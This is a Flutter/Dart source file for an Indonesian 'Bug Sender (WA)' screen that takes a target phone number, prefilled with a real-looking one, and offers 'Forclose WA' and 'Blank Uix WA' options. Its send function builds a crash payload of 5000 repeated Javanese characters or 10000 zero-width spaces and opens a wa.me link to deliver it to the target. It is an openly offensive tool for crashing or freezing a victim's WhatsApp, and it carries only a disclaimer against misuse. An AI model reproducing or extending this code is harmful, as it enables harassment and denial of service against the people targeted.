import 'package:flutter/material.dart';
import 'package:url_launcher/url_launcher.dart';

class BugScreen extends StatefulWidget {
  const BugScreen({super.key});

  @override
  State<BugScreen> createState() => _BugScreenState();
}

class _BugScreenState extends State<BugScreen> {
  final TextEditingController _phoneController = TextEditingController(text: '6285716938153');
  String _selectedBug = 'forclose';

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: const Color(0xFFF4F7FE),
      appBar: AppBar(
        backgroundColor: Colors.transparent,
        elevation: 0,
        title: const Text('Bug Sender (WA)', style: TextStyle(color: Colors.black)),
      ),
      body: SingleChildScrollView(
        padding: const EdgeInsets.all(16),
        child: Column(
          children: [
            Row(
              mainAxisAlignment: MainAxisAlignment.center,
              children: [
                _buildStep('input', Icons.edit, true),
                _buildLine(),
                _buildStep('Process', Icons.settings, false),
                _buildLine(),
                _buildStep('Complete', Icons.check_circle, false),
              ],
            ),
            const SizedBox(height: 24),
            Container(
              padding: const EdgeInsets.all(16),
              decoration: BoxDecoration(color: Colors.white, borderRadius: BorderRadius.circular(16)),
              child: Row(
                children: [
                  const CircleAvatar(backgroundColor: Color(0xFFE8F5E9), child: Icon(Icons.send, color: Colors.green)),
                  const SizedBox(width: 16),
                  const Column(
                    crossAxisAlignment: CrossAxisAlignment.start,
                    children: [
                      Text('Nomor Pengirim Anda', style: TextStyle(fontWeight: FontWeight.bold)),
                      Text('Private Aktif', style: TextStyle(color: Colors.grey, fontSize: 12)),
                    ],
                  ),
                  const Spacer(),
                  Container(
                    padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 4),
                    decoration: BoxDecoration(color: Colors.green, borderRadius: BorderRadius.circular(8)),
                    child: const Text('AKTIF', style: TextStyle(color: Colors.white, fontSize: 10, fontWeight: FontWeight.bold)),
                  )
                ],
              ),
            ),
            const SizedBox(height: 16),
            Container(
              padding: const EdgeInsets.all(16),
              decoration: BoxDecoration(color: Colors.white, borderRadius: BorderRadius.circular(16)),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  const Row(
                    children: [
                      Icon(Icons.phone_android, size: 20),
                      SizedBox(width: 8),
                      Text('Target Number', style: TextStyle(fontWeight: FontWeight.bold)),
                    ],
                  ),
                  const SizedBox(height: 12),
                  TextField(
                    controller: _phoneController,
                    keyboardType: TextInputType.phone,
                    decoration: InputDecoration(
                      prefixIcon: const Icon(Icons.phone, color: Colors.blue),
                      hintText: '628xxx',
                      border: OutlineInputBorder(borderRadius: BorderRadius.circular(12)),
                    ),
                  ),
                  const SizedBox(height: 8),
                  Text('Gunakan kode negara tanpa awalan 0 atau + (contoh: 628xxx)', style: TextStyle(color: Colors.grey[600], fontSize: 11)),
                ],
              ),
            ),
            const SizedBox(height: 16),
            Container(
              padding: const EdgeInsets.all(16),
              decoration: BoxDecoration(color: Colors.white, borderRadius: BorderRadius.circular(16)),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  const Row(
                    children: [
                      Icon(Icons.bug_report, size: 20),
                      SizedBox(width: 8),
                      Text('Pilih Tipe Bug', style: TextStyle(fontWeight: FontWeight.bold)),
                    ],
                  ),
                  const SizedBox(height: 12),
                  Row(
                    children: [
                      _buildBugOption('Forclose WA', '#crash', 'forclose'),
                      const SizedBox(width: 12),
                      _buildBugOption('Blank Uix WA', '#freeze', 'blank'),
                    ],
                  )
                ],
              ),
            ),
            const SizedBox(height: 24),
            SizedBox(
              width: double.infinity,
              height: 50,
              child: ElevatedButton.icon(
                style: ElevatedButton.styleFrom(
                  backgroundColor: const Color(0xFF4A7DFF),
                  foregroundColor: Colors.white,
                  shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(12)),
                ),
                onPressed: () {
                  _sendWaBug();
                },
                icon: const Icon(Icons.send),
                label: const Text('KIRIM BUG KE WA', style: TextStyle(fontSize: 16, fontWeight: FontWeight.bold)),
              ),
            ),
            const SizedBox(height: 16),
            Container(
              padding: const EdgeInsets.all(12),
              decoration: BoxDecoration(color: Colors.white, borderRadius: BorderRadius.circular(12)),
              child: Row(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  const Icon(Icons.warning, color: Colors.orange),
                  const SizedBox(width: 8),
                  Expanded(
                    child: Text(
                      'Gunakan alat ini dengan bijak. Kami tidak bertanggung jawab atas penyalahgunaan.',
                      style: TextStyle(color: Colors.grey[600], fontSize: 11),
                    ),
                  ),
                ],
              ),
            )
          ],
        ),
      ),
    );
  }

  Widget _buildStep(String text, IconData icon, bool active) {
    return Column(
      children: [
        CircleAvatar(
          radius: 16,
          backgroundColor: active ? const Color(0xFF4A7DFF) : Colors.grey[300],
          child: Icon(icon, size: 16, color: Colors.white),
        ),
        const SizedBox(height: 4),
        Text(text, style: TextStyle(fontSize: 10, color: active ? const Color(0xFF4A7DFF) : Colors.grey)),
      ],
    );
  }

  Widget _buildLine() {
    return Container(width: 50, height: 2, margin: const EdgeInsets.only(bottom: 16), color: Colors.grey[300]);
  }

  Widget _buildBugOption(String title, String tag, String value) {
    bool isSelected = _selectedBug == value;
    return Expanded(
      child: GestureDetector(
        onTap: () => setState(() => _selectedBug = value),
        child: Container(
          padding: const EdgeInsets.all(16),
          decoration: BoxDecoration(
            color: isSelected ? const Color(0xFF4A7DFF) : const Color(0xFFF4F7FE),
            borderRadius: BorderRadius.circular(16),
          ),
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.start,
            children: [
              Icon(Icons.settings, color: isSelected ? Colors.white : Colors.grey),
              const SizedBox(height: 8),
              Text(title, style: TextStyle(color: isSelected ? Colors.white : Colors.black, fontWeight: FontWeight.bold, fontSize: 12)),
              const SizedBox(height: 4),
              Container(
                padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 2),
                decoration: BoxDecoration(
                  color: isSelected ? Colors.white.withOpacity(0.2) : Colors.grey[300],
                  borderRadius: BorderRadius.circular(4),
                ),
                child: Text(tag, style: TextStyle(color: isSelected ? Colors.white : Colors.grey[700], fontSize: 10)),
              )
            ],
          ),
        ),
      ),
    );
  }

  Future<void> _sendWaBug() async {
    String target = _phoneController.text;
    if (target.isEmpty) {
      ScaffoldMessenger.of(context).showSnackBar(const SnackBar(content: Text('Target tidak boleh kosong')));
      return;
    }

    String payload = '';
    if (_selectedBug == 'forclose') {
      payload = 'ꦾ' * 5000; 
    } else {
      payload = '\u200B' * 10000;
    }

    final Uri waUri = Uri.parse('https://wa.me/$target?text=$payload');

    try {
      if (!await launchUrl(waUri, mode: LaunchMode.externalApplication)) {
        throw Exception('Tidak bisa membuka WhatsApp');
      }
    } catch (e) {
      ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text('Gagal: $e')));
    }
  }
}
